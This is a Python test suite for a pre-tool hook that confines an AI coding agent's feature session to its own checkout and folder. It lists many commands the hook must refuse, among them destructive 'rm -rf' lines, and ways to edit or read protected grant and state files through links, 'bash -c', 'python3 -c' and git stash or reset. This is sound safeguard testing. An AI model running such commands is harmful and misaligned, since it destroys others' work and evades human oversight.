"""P5b: the gate under specs layout 2: the grant folder, a feature session's own checkout and own folder, the state
files at [split]/ and [split]/[feature]/, one name for one folder, and the commit a session may make in the specs repo.

Every fixture is a main clone, two work checkouts of one origin (the way the driver makes them), and a specs repo in
layout 2 with a project split holding two features.
"""
import glob
import hashlib
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock
from ctl_patch import patch_locked

from helpers import GIT_IDENTITY, PY, RepoCase, SCRIPTS, fake_gh, run_script, write
from test_gate_named_records import bashed

sys.path.insert(0, SCRIPTS)
import check_backlog  # noqa: E402
import check_tests_locked  # noqa: E402
import gate_folders  # noqa: E402
import gate_layout2  # noqa: E402
import gate_project_wire  # noqa: E402
import gate_shell_env  # noqa: E402
import loop_gate  # noqa: E402
import loop_paths  # noqa: E402
import person_step  # noqa: E402
import project_verify  # noqa: E402

STATE = ("status.json", "status.md", "approval.json", "tests-lock.json")
OWN_STATE = "is the loop's own state"
GRANTS = "holds the grants a person gives"
REACH = "a feature session works only in its own checkout"


class Layout2Base(RepoCase):
    """A main clone, the work checkouts of two features, and a layout-2 specs repo with a project split."""

    SPLIT, MINE, THEIRS = "release-1", "csv-export", "login"

    def setUp(self):
        """Build the origin, the clones, the specs repo and the loop home, and link them."""
        super().setUp()
        home, origin = tempfile.TemporaryDirectory(), tempfile.TemporaryDirectory()
        self.addCleanup(home.cleanup)
        self.addCleanup(origin.cleanup)
        self.home, self.origin = os.path.realpath(home.name), os.path.realpath(origin.name)
        self.git("init", "-q", "--bare", "-b", "main", repo=self.origin)
        self.git("remote", "add", "origin", self.origin)
        self.git("push", "-q", "origin", "main")
        self.specs, self.folder = self.specs_repo()
        self.name = os.path.basename(self.folder)
        self.env = {"ENGINEERING_LOOP_SPECS": self.specs, "ENGINEERING_LOOP_HOME": self.home, **GIT_IDENTITY}
        fake_gh(self, self.env)
        self.split = os.path.join(self.folder, self.SPLIT)
        write(self.folder, ".layout", "specs-layout: 2\n")
        write(self.folder, ".production-key", loop_paths.project_key(self.repo) + "\n")
        write(self.folder, "engineering-loop.md", "settings\n")
        write(self.split, "split.md", "kind: project\n")
        write(self.split, "brief.md", "brief\n")
        write(self.split, "engineering-loop.md", "budget\n")
        for name in STATE[:3]:  # no tests lock: a split has one only once a feature has merged
            write(self.split, name, "{}\n")
        for feature in (self.MINE, self.THEIRS):
            self.make_feature(self.split, feature)
        self.git("add", "-A", repo=self.specs)
        self.git("commit", "-q", "-m", "layout 2", repo=self.specs)
        code, _, err = run_script("loop_paths.py", "set", "--specs", self.specs, "--name", self.name, "--repo",
                                  self.repo, env=self.env)
        self.assertEqual(code, 0, err)
        self.mine = self.checkout(self.MINE)
        self.theirs = self.checkout(self.THEIRS)
        self.mine_folder = os.path.join(self.split, self.MINE)
        self.theirs_folder = os.path.join(self.split, self.THEIRS)

    @staticmethod
    def make_feature(split, name, extra=()):
        """Write a feature folder: its document, its spec and plan, its state files and its working file."""
        folder = os.path.join(split, name)
        for file in ("feature.md", "spec.md", "plan.md", "verify.md", "result.json", "claim", "approval.json", *extra):
            write(folder, file, "{}\n" if file.endswith(".json") or file.endswith(".jsonl") else "x\n")
        return folder

    def checkout(self, feature):
        """Clone the origin into the loop's work folder, as the driver does, on the feature's branch."""
        path = os.path.join(self.home, "work", self.name, feature)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        self.git("clone", "-q", self.origin, path, repo=self.home)
        self.git("checkout", "-q", "-b", f"loop/{feature}", repo=path)
        return os.path.realpath(path)

    def refusals(self, command, cwd=None, session=None, env=None):
        """Return the findings of the gate for a shell command judged as the hook would, for a session in `session`."""
        loop_gate.known.cache_clear()
        settings = {**self.env, **(env or {})}
        if session:
            settings["CLAUDE_PROJECT_DIR"] = session
        with mock.patch.dict(os.environ, settings):
            return loop_gate.Judge().run(command, cwd or session or self.repo)

    def answer(self, tool, tool_input, cwd=None, session=None):
        """Send a pre-tool hook event and return the parsed answer, or None when the hook is silent."""
        payload = {"session_id": "s-1", "transcript_path": "t.jsonl", "cwd": cwd or session or self.repo,
                   "permission_mode": "default", "hook_event_name": "PreToolUse", "tool_name": tool,
                   "tool_use_id": "toolu_1", "tool_input": tool_input}
        env = {**self.env, **({"CLAUDE_PROJECT_DIR": session} if session else {})}
        code, out, err = run_script("loop_gate.py", "hook", env=env, stdin=json.dumps(payload))
        self.assertEqual(code, 0, err)
        return json.loads(out) if out.strip() else None

    def file_tool(self, tool, path, session=None):
        """Send a Write or Edit call on a path and return the hook's reason for refusing it, or ''."""
        said = self.answer(tool, {"file_path": path, "content": "x\n", "old_string": "a", "new_string": "b"},
                           session=session)
        return (said or {}).get("permissionDecisionReason", "")

    def refused(self, command, needle, cwd=None, session=None):
        """Say whether the gate refuses a command with a finding that holds the needle."""
        return any(needle in str(item) for item in self.refusals(command, cwd, session))

    def commit_specs(self, message="state"):
        """Commit everything in the specs repo."""
        self.git("add", "-A", repo=self.specs)
        self.git("commit", "-q", "-m", message, repo=self.specs)


class GrantFolder(Layout2Base):
    """The gate refuses the reads and writes of person-step-grants/ that it can see (it cannot see code run from a script)."""

    def setUp(self):
        """Put a grant in the folder, as the hook does."""
        super().setUp()
        with mock.patch.dict(os.environ, self.env):
            record = person_step.write_grant("project_run.py", ["unpark", "--item", "W001", "--repo", "."], self.repo,
                                             "x", "toolu_1", "s-1")
        self.folder_of_grants = os.path.join(self.home, person_step.GRANT_DIR)
        self.grant = os.path.join(self.folder_of_grants, record["line_sha256"][:32] + ".json")
        self.assertTrue(os.path.isfile(self.grant))

    def test_each_shell_write_delete_and_move_is_refused_from_anywhere(self):
        for target in (self.grant, os.path.join(self.folder_of_grants, "new.json"), self.folder_of_grants):
            for command in (f"echo x > {target}", f"echo x >> {target}", f"printf x | tee {target}", f"cp other {target}",
                            f"mv other {target}", f"mv {target} other", f"rm {target}", f"rm -rf {target}",
                            f"truncate -s 0 {target}", f"sed -i s/a/b/ {target}", f"dd of={target} < /dev/null",
                            f"install -m 644 other {target}", f"ln -s other {target}",
                            f"python3 -c \"open('{target}', 'w').write('x')\"",
                            f"python3 -c \"import os; os.remove('{target}')\""):
                for cwd in (self.repo, self.mine, self.home):
                    with self.subTest(command=command, cwd=cwd):
                        self.assertTrue(self.refused(command, GRANTS, cwd), self.refusals(command, cwd))

    def test_each_read_is_refused(self):
        for command in (f"cat {self.grant}", f"head -c 20 {self.grant}", f"tail {self.grant}", f"grep s-1 {self.grant}",
                        f"grep -r s-1 {self.folder_of_grants}", f"cat {self.folder_of_grants}/*",
                        f"cat {self.folder_of_grants}/*.json", f"ls {self.folder_of_grants}", f"cat < {self.grant}",
                        f"cp {self.grant} copy.json", f"python3 -c \"print(open('{self.grant}').read())\"",
                        f"python3 -c \"import json; json.load(open('{self.grant}'))\"",
                        f"cd {self.folder_of_grants} && cat *", f"cat $HOME/.engineering-loop/{person_step.GRANT_DIR}/x",
                        f"bash -c 'cat {self.grant}'", f"sh -c \"cat {self.folder_of_grants}/a\"",
                        f"cat {self.home}/person-step-g*/*", f"cat {self.home}/{person_step.GRANT_DIR}/../"
                        f"{person_step.GRANT_DIR}/x"):
            for cwd in (self.repo, self.mine):
                with self.subTest(command=command, cwd=cwd):
                    self.assertTrue(self.refused(command, GRANTS, cwd), self.refusals(command, cwd))

    def test_a_file_tool_write_or_edit_is_refused(self):
        for tool in ("Write", "Edit", "MultiEdit", "NotebookEdit"):
            for target in (self.grant, os.path.join(self.folder_of_grants, "new.json")):
                self.assertIn(GRANTS, self.file_tool(tool, target), (tool, target))

    def test_a_hard_link_to_a_grant_is_not_written_through(self):
        link = os.path.join(self.repo, "kept.json")
        os.link(self.grant, link)
        self.assertTrue(self.refused(f"echo x > {link}", "is the loop's own state", self.repo),
                        self.refusals(f"echo x > {link}", self.repo))

    def test_a_word_beside_it_and_a_search_for_the_name_pass(self):
        for command in (f"echo {person_step.GRANT_DIR}", f"grep -rn {person_step.GRANT_DIR} .",
                        f"git commit --allow-empty -m 'protect {person_step.GRANT_DIR}'",
                        f"cat {self.home}/notes.md", f"ls {self.home}", f"echo x > {self.home}/person-step-grant-notes",
                        "cat person-step-grants", f"cat {self.repo}/{person_step.GRANT_DIR}/x",
                        f"git commit --allow-empty -m \"$(cat <<'EOF'\nprotect {person_step.GRANT_DIR}/ and more\nEOF\n)\"",
                        f"echo \"$HOME is not {person_step.GRANT_DIR}\""):
            self.assertFalse(self.refused(command, GRANTS, self.repo), (command, self.refusals(command, self.repo)))


class GateFiles(Layout2Base):
    """gate_layout2.py is guarded as every other gate_* script is: a session cannot edit the gate's own files."""

    def test_a_write_to_the_new_module_is_refused_as_one_to_gate_folders_is(self):
        for session in (self.mine, None):
            for how in ("echo x > {0}", "sed -i s/a/b/ {0}", "rm {0}", "mv {0} elsewhere", "cp other {0}",
                        "python3 -c \"open('{0}', 'w').write('x')\"", "tee {0}"):
                answers = {name: self.refusals(how.format(os.path.join(SCRIPTS, name)), self.repo, session)
                           for name in ("gate_folders.py", "gate_layout2.py")}
                self.assertTrue(answers["gate_folders.py"], how)
                self.assertTrue(answers["gate_layout2.py"], (how, answers))
                self.assertEqual([line.replace("gate_layout2", "gate_folders") for line in answers["gate_layout2.py"]],
                                 answers["gate_folders.py"], how)

    def test_a_file_tool_write_to_it_is_refused_as_one_to_gate_folders_is(self):
        for tool in ("Write", "Edit"):
            folders = self.file_tool(tool, os.path.join(SCRIPTS, "gate_folders.py"), session=self.mine)
            layout2 = self.file_tool(tool, os.path.join(SCRIPTS, "gate_layout2.py"), session=self.mine)
            self.assertTrue(folders, tool)
            self.assertEqual(layout2.replace("gate_layout2", "gate_folders"), folders, tool)

    def test_it_is_in_the_lists_the_other_gate_libraries_are_in(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        for relative in ("tests/test_figure.py", "tests/test_skill_commands.py"):
            with open(os.path.join(root, relative), encoding="utf-8") as handle:
                text = handle.read()
            for name in ("gate_folders.py", "gate_layout2.py"):
                self.assertIn(f'"{name}"', text, (relative, name))


class Reach(Layout2Base):
    """A feature session works in its own checkout: another feature's work folder is not reached."""

    def refused_here(self, command, cwd=None):
        """Say whether the session of the first feature is refused a command for reaching another checkout."""
        return self.refused(command, REACH, cwd, session=self.mine)

    def test_a_command_that_names_or_runs_in_another_features_checkout_is_refused(self):
        other, work = self.theirs, os.path.dirname(self.theirs)
        for command in (f"git -C {other} status", f"git -C {other} commit -m x", f"cat {other}/README.md",
                        f"cd {other} && ls", f"ls {other}", f"echo x > {other}/new.txt", f"rm -rf {other}",
                        f"cp {other}/README.md here.md", f"ls {work}/*", f"rm -rf {work}", f"ls {work}",
                        f"git --git-dir={other}/.git log", f"git -C ../{self.THEIRS} log",
                        f"python3 -c \"open('{other}/README.md').read()\"", f"bash -c 'cat {other}/README.md'",
                        f"cat < {other}/README.md", f"cat {work}/log*/README.md"):
            with self.subTest(command=command):
                self.assertTrue(self.refused_here(command, self.mine), self.refusals(command, self.mine, self.mine))
        for command in ("ls ..", "rm -rf ../*", "cat ../../*/*/README.md", f"ls {os.path.dirname(work)}"):
            self.assertTrue(self.refused_here(command, self.mine), command)
        self.assertTrue(self.refused_here("ls", self.theirs))
        self.assertTrue(self.refused_here("git status", other))

    def test_its_own_checkout_and_everything_beside_the_work_folder_passes(self):
        for command in ("ln -s ../lib lib", "ln -sf ../shared/config.json config.json", "cat ../notes.txt",
                        "git status", "git log --oneline", "ls", "cat README.md", f"cat {self.mine}/README.md",
                        f"git -C {self.mine} status", "echo x > notes.txt", "rm -f notes.txt", f"ls {self.mine}",
                        f"cat {self.repo}/README.md", f"ls {self.specs}", f"cat {self.home}/repos.json",
                        "python3 -c \"print(1)\""):
            with self.subTest(command=command):
                self.assertFalse(self.refused_here(command, self.mine), self.refusals(command, self.mine, self.mine))

    def test_the_rule_is_for_a_feature_session_only(self):
        for session in (self.repo, None):  # a person's session on the main clone, or no project folder at all
            self.assertFalse(self.refused(f"git -C {self.theirs} status", REACH, self.repo, session=session))
        self.git("checkout", "-q", "-b", "other", repo=self.mine)  # off its branch it is still that feature's checkout
        self.assertTrue(self.refused_here(f"git -C {self.theirs} status", self.mine))

    def test_a_layout_1_session_is_judged_as_before(self):
        os.remove(os.path.join(self.folder, ".layout"))
        os.rename(self.split, os.path.join(self.folder, "project"))
        self.assertFalse(self.refused_here(f"git -C {self.theirs} status", self.mine))

    def test_a_file_tool_call_on_another_features_checkout_is_refused(self):
        for tool in ("Write", "Edit"):
            self.assertIn(REACH, self.file_tool(tool, os.path.join(self.theirs, "new.txt"), session=self.mine), tool)
            self.assertEqual(self.file_tool(tool, os.path.join(self.mine, "new.txt"), session=self.mine), "", tool)
            self.assertEqual(self.file_tool(tool, os.path.join(self.theirs, "new.txt"), session=self.repo), "", tool)


class StateFiles(Layout2Base):
    """The driver's and the scripts' files at [split]/ and [split]/[feature]/ are not written by a session."""

    def targets(self):
        """Return the state files the gate protects in the layout-2 project, as absolute paths."""
        found = [os.path.join(self.split, name) for name in STATE]
        for folder in (self.mine_folder, self.theirs_folder):
            found += [os.path.join(folder, name) for name in ("item.json", "tests-lock.json", "approval.json")]
            found.append(os.path.join(folder, ".run", "run-log.jsonl"))
        return found

    def test_each_shell_write_to_each_state_file_is_refused(self):
        for target in self.targets():
            for command in (f"echo x > {target}", f"echo x >> {target}", f"printf x | tee {target}",
                            f"sed -i s/a/b/ {target}", f"cp /dev/null {target}", f"mv other.json {target}",
                            f"mv {target} other.json", f"rm {target}", f"truncate -s 0 {target}",
                            f"python3 -c \"open('{target}', 'w').write('x')\"",
                            f"cd {os.path.dirname(target)} && echo x > {os.path.basename(target)}"):
                for session in (self.mine, None):
                    with self.subTest(command=command, session=session):
                        self.assertTrue(self.refused(command, OWN_STATE, self.repo, session),
                                        self.refusals(command, self.repo, session))

    def test_a_state_file_in_a_split_or_feature_that_is_not_there_yet_is_guarded(self):
        for target in (os.path.join(self.folder, "release-2", "status.json"),
                       os.path.join(self.split, "new-feature", "item.json"),
                       os.path.join(self.split, "new-feature", ".run", "run-log.jsonl")):
            self.assertTrue(self.refused(f"echo x > {target}", OWN_STATE, self.repo, self.mine), target)

    def test_a_file_tool_write_is_refused(self):
        for tool in ("Write", "Edit"):
            for target in self.targets():
                self.assertIn(OWN_STATE, self.file_tool(tool, target, session=self.mine), (tool, target))

    def test_reading_them_and_writing_a_run_output_pass(self):
        for target in self.targets():
            self.assertFalse(self.refused(f"cat {target}", OWN_STATE, self.repo, self.mine), target)
        for name in ("spec.md", "plan.md", "verify.md", "run-summary.md", "result.json", ".run/progress.md"):
            target = os.path.join(self.mine_folder, name)
            self.assertEqual(self.refusals(f"echo x > {target}", self.repo, self.mine), [], name)
            self.assertEqual(self.file_tool("Write", target, session=self.mine), "", name)

    def test_the_same_names_in_the_production_repo_are_not_the_loops_state(self):
        for name in ("specs/api/status.json", "release-1/status.json", "release-1/csv-export/item.json"):
            write(self.mine, name, "{}\n")
            self.assertEqual(self.refusals(f"echo x > {name}", self.mine, self.mine), [], name)
        self.assertEqual(self.file_tool("Write", os.path.join(self.mine, "specs/api/status.json"),
                                        session=self.mine), "")

    def test_a_splits_settings_are_not_changed_during_a_run(self):
        target = os.path.join(self.split, "engineering-loop.md")
        self.assertTrue(self.refused(f"echo x > {target}", "is not changed during a run", self.repo, self.mine))
        self.assertTrue(self.refused(f"rm {os.path.join(self.folder, 'engineering-loop.md')}",
                                     "is not changed during a run", self.repo, self.mine))
        self.assertFalse(self.refused(f"echo x > {target}", "is not changed during a run", self.repo, self.repo))


class OwnFolder(Layout2Base):
    """A feature session changes its own feature folder in the specs repo, and nothing else under the project."""

    def test_another_features_files_are_refused_by_name(self):
        for name in ("result.json", "plan.md", "verify.md", "spec.md", "feature.md", "claim", "run-summary.md",
                     "notes.md", ".run/progress.md", "ref/x.png"):
            target = os.path.join(self.theirs_folder, name)
            for command in (f"echo x > {target}", f"cp other {target}", f"mv {target} other", f"rm {target}",
                            f"sed -i s/a/b/ {target}", f"printf x | tee {target}",
                            f"python3 -c \"open('{target}', 'w').write('x')\""):
                with self.subTest(command=command):
                    self.assertTrue(self.refused(command, f"feature {self.MINE} may not change feature {self.THEIRS}",
                                                 self.repo, self.mine), self.refusals(command, self.repo, self.mine))
            self.assertIn(f"feature {self.MINE} may not change feature {self.THEIRS}",
                          self.file_tool("Write", target, session=self.mine), name)

    def test_the_splits_documents_and_the_project_folder_are_refused(self):
        for target in (os.path.join(self.split, "brief.md"), os.path.join(self.split, "rules.md"),
                       os.path.join(self.split, "design", "a.md"), os.path.join(self.folder, "notes.md"),
                       os.path.join(self.folder, "release-2", "brief.md"),
                       os.path.join(self.split, "new-feature", "spec.md")):
            self.assertTrue(self.refused(f"echo x > {target}", "outside this run's folder", self.repo, self.mine),
                            self.refusals(f"echo x > {target}", self.repo, self.mine))
            self.assertIn("outside this run's folder", self.file_tool("Write", target, session=self.mine), target)

    def test_its_own_folder_and_the_rest_of_the_specs_repo_are_not_refused(self):
        for target in (os.path.join(self.mine_folder, "plan.md"), os.path.join(self.mine_folder, "notes", "a.md"),
                       os.path.join(self.specs, "README.md"), os.path.join(self.specs, "other-project", "x.md")):
            self.assertEqual(self.refusals(f"echo x > {target}", self.repo, self.mine), [], target)

    def test_a_person_session_off_a_loop_branch_may_write_any_feature(self):
        target = os.path.join(self.theirs_folder, "plan.md")
        self.assertEqual(self.refusals(f"echo x > {target}", self.repo, self.repo), [])
        self.assertEqual(self.refusals(f"echo x > {target}", self.repo, None), [])

    def test_a_link_to_another_features_file_is_not_made_and_one_made_before_is_not_written_through(self):
        theirs = os.path.join(self.theirs_folder, "plan.md")
        link = os.path.join(self.mine_folder, "linked.md")
        self.assertTrue(self.refused(f"ln {theirs} {link}", "", self.repo, self.mine),
                        self.refusals(f"ln {theirs} {link}", self.repo, self.mine))
        self.assertTrue(self.refusals(f"ln -s {theirs} {link}", self.repo, self.mine))
        os.link(theirs, link)
        self.assertTrue(self.refused(f"echo x > {link}", OWN_STATE, self.repo, self.mine),
                        self.refusals(f"echo x > {link}", self.repo, self.mine))

    def test_a_symbolic_link_in_its_own_folder_to_another_feature_is_not_written_through(self):
        link = os.path.join(self.mine_folder, "elsewhere.md")
        os.symlink(os.path.join(self.theirs_folder, "plan.md"), link)
        self.assertTrue(self.refused(f"echo x > {link}", f"may not change feature {self.THEIRS}", self.repo,
                                     self.mine), self.refusals(f"echo x > {link}", self.repo, self.mine))

    def test_the_call_is_judged_by_the_sessions_own_checkout_not_the_one_a_command_names(self):
        target = os.path.join(self.theirs_folder, "plan.md")
        # a session of the first feature in the second one's checkout: it is the first feature's folder it may change
        self.assertTrue(self.refused(f"echo x > {target}", f"may not change feature {self.THEIRS}", self.theirs,
                                     self.mine))
        judge = loop_gate.Judge()
        judge.start = self.theirs
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.mine}):
            loop_gate.known.cache_clear()
            runs = judge.specs_runs(self.specs)
        self.assertEqual([run for _, _, run in runs], [self.mine_folder])
        judge = loop_gate.Judge()
        judge.start = self.theirs
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.theirs}):
            loop_gate.known.cache_clear()
            self.assertEqual([run for _, _, run in judge.specs_runs(self.specs)], [self.theirs_folder])


class NameInUse(Layout2Base):
    """One name, one folder, over every split: a write that would make a second folder of a name in use is refused."""

    def test_a_second_folder_of_a_feature_name_is_refused_in_any_split_and_at_the_top(self):
        for target in (os.path.join(self.folder, "release-2", self.THEIRS, "feature.md"),
                       os.path.join(self.folder, self.THEIRS, "feature.md"),
                       os.path.join(self.split, "release-1b", "x.md") if False else
                       os.path.join(self.folder, self.THEIRS)):
            for session in (self.mine, self.repo):
                with self.subTest(target=target, session=session):
                    self.assertTrue(self.refused(f"echo x > {target}", "one name, one folder", self.repo, session),
                                    self.refusals(f"echo x > {target}", self.repo, session))
        self.assertIn("one name, one folder", self.file_tool("Write", os.path.join(
            self.folder, "release-2", self.THEIRS, "feature.md"), session=self.repo))

    def test_a_feature_named_like_a_split_and_a_split_named_like_a_feature_are_refused(self):
        self.assertTrue(self.refused(f"echo x > {os.path.join(self.split, 'release-1', 'feature.md')}",
                                     "one name, one folder", self.repo, self.repo))
        self.assertTrue(self.refused(f"mkdir -p {self.folder}/{self.MINE}/x && echo x > {self.folder}/{self.MINE}/x/a",
                                     "one name, one folder", self.repo, self.repo))

    def test_a_new_name_and_a_folder_that_is_there_pass(self):
        for target in (os.path.join(self.folder, "release-2", "export-2", "feature.md"),
                       os.path.join(self.split, "export-2", "feature.md"),
                       os.path.join(self.split, self.THEIRS, "notes.md"), os.path.join(self.folder, "release-2")):
            self.assertFalse(self.refused(f"echo x > {target}", "one name, one folder", self.repo, self.repo), target)

    def test_a_layout_1_project_keeps_its_number_rule(self):
        os.remove(os.path.join(self.folder, ".layout"))
        os.rename(self.split, os.path.join(self.folder, "project"))
        write(self.folder, "001-export/spec.md", "x\n")
        self.commit_specs("one")
        self.assertTrue(self.refused(f"echo x > {os.path.join(self.folder, '001-other', 'spec.md')}",
                                     "one number, one folder", self.repo, self.repo))


class SharedIndex(Layout2Base):
    """Two sessions share one specs index: a commit names its files, and only files of the session's own folder."""

    def git_in_specs(self, command, session=None):
        """Return the findings for a git command on the specs repo, run from the session's checkout."""
        return self.refusals(f"git -C {self.specs} {command}", session or self.mine, session or self.mine)

    def test_a_commit_that_names_no_file_or_takes_every_staged_one_is_refused(self):
        for command in ("commit -m x", "commit -a -m x", "commit --all -m x", "commit -am x", "commit -i -m x",
                        "commit --include -m x", "commit --amend -m x", "commit --amend --no-edit",
                        "commit -m x --amend -- notes.md", "commit"):
            with self.subTest(command=command):
                self.assertTrue(self.git_in_specs(command), command)

    def test_a_commit_that_names_files_of_its_own_folder_passes_and_another_folders_is_refused(self):
        own = os.path.join(self.mine_folder, "plan.md")
        self.assertEqual(self.git_in_specs(f"commit -m x -- {own}"), [])
        self.assertEqual(self.git_in_specs(f"commit -m x -- {self.mine_folder}/plan.md {self.mine_folder}/spec.md"), [])
        for path in (os.path.join(self.theirs_folder, "plan.md"), os.path.join(self.split, "brief.md"),
                     self.split, self.specs, "."):
            with self.subTest(path=path):
                self.assertTrue(self.git_in_specs(f"commit -m x -- {path}"), path)

    def test_another_sessions_staged_file_cannot_ride_in_a_commit(self):
        theirs = os.path.join(self.theirs_folder, "plan.md")
        write(os.path.dirname(theirs), "plan.md", "staged by the other session\n")
        self.git("add", theirs, repo=self.specs)
        self.assertTrue(self.git_in_specs("commit -m x"))
        self.assertEqual(self.git_in_specs(f"commit -m x -- {os.path.join(self.mine_folder, 'plan.md')}"), [])
        self.assertTrue(self.git_in_specs("commit -m x -a"))

    def test_a_stash_and_a_reset_of_the_index_are_refused_but_unstaging_its_own_files_passes(self):
        for command in ("stash", "stash push", "stash -u", "reset", "reset --hard", "reset --soft HEAD~1",
                        "reset HEAD", "reset -- .", f"reset -- {os.path.join(self.theirs_folder, 'plan.md')}",
                        f"reset --mixed -- {self.mine_folder}/plan.md"):
            with self.subTest(command=command):
                self.assertTrue(self.git_in_specs(command), command)
        self.assertEqual(self.git_in_specs(f"reset -- {self.mine_folder}/plan.md"), [])
        self.assertEqual(self.git_in_specs(f"reset -q -- {self.mine_folder}/plan.md"), [])

    def test_a_person_session_and_the_production_repo_are_judged_as_before(self):
        self.assertEqual(self.git_in_specs("commit -m x", session=self.repo), [])
        self.assertEqual(self.git_in_specs("stash", session=self.repo), [])
        self.assertEqual(self.refusals("git stash list", self.mine, self.mine), [])


class ItemRun(Layout2Base):
    """A feature run of a project split: item.json and the split's and feature's approvals, each as committed."""

    def setUp(self):
        """Approve the split and the first feature as the person's step does, commit item.json as the driver does."""
        super().setUp()
        self.approve_split()
        self.approve_feature()
        write(self.mine_folder, "item.json", json.dumps(self.item(), indent=2, sort_keys=True) + "\n")
        self.commit_specs("item")
        self.git("push", "-q", "origin", "main:refs/heads/project/release-1")
        self.git("fetch", "-q", "origin", repo=self.mine)

    def approve_split(self, by="Dev"):
        """Write the split's approval.json for its documents as they are, and return its approved content."""
        files, _ = check_backlog.tracked_files(self.split)
        write(self.split, "approval.json", json.dumps({"files": files, "approved_by": by, "approved_at": "t"}) + "\n")
        return loop_paths.approved_content(os.path.join(self.split, "approval.json"))

    def approve_feature(self, folder=None):
        """Write a feature's approval.json for its files as they are, tied to the split's approved content."""
        folder = folder or self.mine_folder
        files, _ = check_backlog.feature_files(folder)
        content = loop_paths.approved_content(os.path.join(self.split, "approval.json"))
        write(folder, "approval.json", json.dumps({"feature": os.path.basename(folder), "files": files,
                                                   "split_content": content, "by": "Dev", "at": "t"}) + "\n")

    def item(self):
        """Return the item.json the driver writes at run start."""
        return {"feature": self.MINE, "base": f"project/{self.SPLIT}",
                "split_content": loop_paths.approved_content(os.path.join(self.split, "approval.json")),
                "feature_content": loop_paths.approved_content(os.path.join(self.mine_folder, "approval.json"))}

    def check(self, event="commit", **kwargs):
        """Return the gate's findings for an event of the first feature's checkout, or the CannotCheck's text."""
        loop_gate.known.cache_clear()
        try:
            with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.mine}):
                return loop_gate.check(self.mine, event, **kwargs)
        except loop_gate.CannotCheck as error:
            return [f"cannot check: {error}"]

    def said(self, needle, **kwargs):
        """Say whether a check names the needle."""
        return any(needle in line for line in self.check(**kwargs))

    def test_a_run_whose_item_and_approvals_stand_is_judged_and_passes(self):
        self.assertEqual(self.check(), [])

    def test_item_json_changed_after_it_was_committed_is_refused(self):
        item = self.item()
        item["feature_content"] = "0" * 64
        write(self.mine_folder, "item.json", json.dumps(item) + "\n")
        self.assertTrue(self.said("item.json may not change after reserve"), self.check())
        os.remove(os.path.join(self.mine_folder, "item.json"))
        self.assertTrue(self.said("is gone"), self.check())

    def test_a_malformed_or_foreign_item_json_cannot_be_checked(self):
        for item in ({"item": "W001", "base": "project/release-1", "approval": "0" * 64},
                     {**self.item(), "feature": self.THEIRS}, {**self.item(), "base": "project/other"},
                     {**self.item(), "split_content": "zz"}):
            write(self.mine_folder, "item.json", json.dumps(item) + "\n")
            self.assertTrue(self.said("cannot check"), (item, self.check()))

    def test_a_split_document_edited_after_the_approval_is_refused(self):
        write(self.split, "brief.md", "changed\n")
        self.assertTrue(self.said("split approval"), self.check())
        self.assertTrue(self.said("brief.md was changed after approval"), self.check())

    def test_a_feature_file_edited_after_the_approval_is_refused(self):
        write(self.mine_folder, "feature.md", "changed\n")
        self.assertTrue(self.said("feature approval"), self.check())
        self.assertFalse(self.said("split approval"), self.check())

    def test_a_split_approved_again_with_other_content_voids_the_item(self):
        write(self.split, "brief.md", "a new brief\n")
        self.approve_split()
        self.commit_specs("approve again")
        self.assertTrue(self.said("item.json's split_content is not the approved content"), self.check())

    def test_a_split_approved_again_for_the_same_documents_changes_nothing(self):
        self.approve_split(by="Someone Else")
        self.commit_specs("approve again")
        self.assertEqual(self.check(), [])

    def test_an_approval_that_is_not_committed_or_was_edited_is_refused(self):
        write(self.split, "approval.json", json.dumps({"files": {}}) + "\n")
        self.assertTrue(self.said("has uncommitted changes"), self.check())
        self.git("rm", "-q", "--cached", "-f", os.path.join(self.mine_folder, "approval.json"), repo=self.specs)
        self.git("commit", "-q", "-m", "drop", repo=self.specs)
        self.assertTrue(self.said("approval.json is not committed"), self.check())

    def test_a_feature_of_a_project_split_with_no_item_json_is_a_finding_and_a_single_split_is_not(self):
        loop_gate.known.cache_clear()
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.theirs}):
            found = loop_gate.check(self.theirs, "commit")
        self.assertTrue(any("has no committed item.json" in line for line in found), found)
        os.remove(os.path.join(self.split, "approval.json"))  # a single split: it never has an approval
        self.git("rm", "-q", "-f", os.path.join(self.split, "approval.json"), repo=self.specs)
        self.git("commit", "-q", "-m", "single", repo=self.specs)
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.theirs}):
            self.assertFalse(any("item.json" in line for line in loop_gate.check(self.theirs, "commit")))

    def test_a_feature_named_with_a_leading_number_is_judged_by_its_name_not_as_spec_2(self):
        folder = self.make_feature(self.split, "2-factor")
        self.approve_feature(folder)
        write(folder, "item.json", json.dumps({
            "feature": "2-factor", "base": f"project/{self.SPLIT}",
            "split_content": loop_paths.approved_content(os.path.join(self.split, "approval.json")),
            "feature_content": loop_paths.approved_content(os.path.join(folder, "approval.json"))}) + "\n")
        self.commit_specs("2-factor")
        self.git("checkout", "-q", "-b", "loop/2-factor", repo=self.mine)
        self.assertEqual(self.check(), [])
        write(folder, "feature.md", "changed\n")
        self.assertTrue(self.said("feature approval"), self.check())

    def test_an_item_merges_only_into_its_splits_branch(self):
        item = loop_gate.read_item2(self.mine_folder)
        self.assertEqual(loop_gate.rule_item_base(item, f"project/{self.SPLIT}", "pr"), [])
        self.assertTrue(loop_gate.rule_item_base(item, "main", "pr"))
        self.assertTrue(loop_gate.rule_item_base(item, "project/release-2", "merge"))
        self.assertTrue(loop_gate.rule_base_change(item, "main", "main"))
        self.assertEqual(loop_gate.rule_base_change(item, f"project/{self.SPLIT}", "main"), [])

    LOCKED = "tests/test_locked.py"

    def lock_split(self, text="locked\n"):
        """Write a split tests lock that names tests/test_locked.py as an earlier feature locked it, and return it."""
        sha = hashlib.sha256(text.encode("utf-8")).hexdigest()
        write(self.split, "tests-lock.json", json.dumps({"changes": [], "tasks": {self.THEIRS: {"files": {
            self.LOCKED: sha}}}}) + "\n")

    def test_the_lock_rule_judges_a_split_that_had_a_lock_and_has_nothing_to_judge_in_one_that_never_did(self):
        self.assertEqual(self.check(), [])  # nothing locked, nothing merged: the project lock has nothing to judge
